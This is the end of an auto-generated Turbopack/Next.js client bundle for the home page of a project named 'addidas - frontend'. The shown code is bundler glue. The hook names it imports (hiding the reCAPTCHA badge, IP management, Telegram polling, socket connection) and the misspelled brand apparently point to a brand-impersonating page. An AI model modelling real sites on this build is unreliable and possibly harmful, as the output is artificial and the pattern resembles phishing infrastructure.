        __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useHideRecaptchaBadge$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useHideRecaptchaBadge"],
        __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useInitialSetup$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useInitialSetup"],
        __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useIPManagement$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useIPManagement"],
        __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useTelegramPolling$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useTelegramPolling"],
        __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$socket$2f$useSocketConnection$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useSocketConnection"]
    ];
});
_c = Home;
var _c;
__turbopack_context__.k.register(_c, "Home");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[next]/entry/page-loader.ts { PAGE => \"[project]/Desktop/addidas - frontend/pages/index.js [client] (ecmascript)\" } [client] (ecmascript)", ((__turbopack_context__, module, exports) => {

const PAGE_PATH = "/";
(window.__NEXT_P = window.__NEXT_P || []).push([
    PAGE_PATH,
    ()=>{
        return __turbopack_context__.r("[project]/Desktop/addidas - frontend/pages/index.js [client] (ecmascript)");
    }
]);
// @ts-expect-error module.hot exists
if (module.hot) {
    // @ts-expect-error module.hot exists
    module.hot.dispose(function() {
        window.__NEXT_P.push([
            PAGE_PATH
        ]);
    });
}
}),
"[hmr-entry]/hmr-entry.js { ENTRY => \"[project]/Desktop/addidas - frontend/pages/index\" }", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.r("[next]/entry/page-loader.ts { PAGE => \"[project]/Desktop/addidas - frontend/pages/index.js [client] (ecmascript)\" } [client] (ecmascript)");
}),
]);

//# sourceMappingURL=%5Broot-of-the-server%5D__4574aa01._.js.map